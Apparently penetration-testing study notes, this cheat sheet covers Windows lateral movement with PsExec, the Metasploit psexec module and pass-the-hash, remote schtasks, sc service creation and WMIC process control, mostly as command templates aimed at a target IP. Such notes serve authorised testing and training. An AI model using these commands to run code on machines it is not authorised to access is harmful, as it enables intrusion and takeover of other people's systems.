# Powershell
## PsExec
- PsExec executes programs on remote systems
- It does it without copying to persistent storage.
- It runs in memory only.
- you can manage devices separated by domain and site boundaries.
- Requires SMB session with the remote user.
- C:\> psexec \\[remoteIP] -u [user] -p [pass] [command]
- C:\> psexec \\192.168.1.175 -u administrator -p P@$$word! cmd.exe
- msf > use exploit/windows/smb/psexec
- pass-the-hash attack => authentication without cracking the password, just using the actual hash.
- need to have file and print sharing (tcp/445) enabled on our target machine.
## Schtasks
- C:\> schtasks /create /tn [TaskName] /s [targetIP_or_Name] /u [domain\user] /p [pass] /st [startTime] /sd [startDate] /tr [command]
- [user] is a user with admin privs of for SYSTEM, use /ru SYSTEM
- C:\> net use \\[targetIP_or_Name] [password] /u:[administrator]
- C:\> schtasks /create /tn [TaskName] /s [targetIP_or_Name]
- meterpreter > run schtasksabuse -c "[bommands]" -t [targetIP]
- to check the status of a tasks with
    - C:\> schtasks /query /s [targetIP]
## SC: Service Controller command
- C:\> net use \\[targetIP] [password] /u:[administrator]
- C:\> sc \\[targetIP] create [svcName] binpath= [command]
- C:\> sc \\[targetIP] start [svcName]
- services run for 30 seconds and then get killed
- C:\> sc \\[targetIP] create [svcName] binpath= "cmd.exe /k [command]"
## WMIC: Windows Management Instruction Control
- C:\> wmic /node:[targetIP] /user:[admin] /password:[pass] process call create [command]
- C:\> wmic /node:[targetIP] /user:[admin] /password:[pass] process list brief
- C:\> wmic /node:[targetIP] /user:[admin] /password:[pass] process where processid="[PID]" delete
- C:\> wmic /node:[targetIP] /user:[admin] /password:[pass] process where name="[name]" delete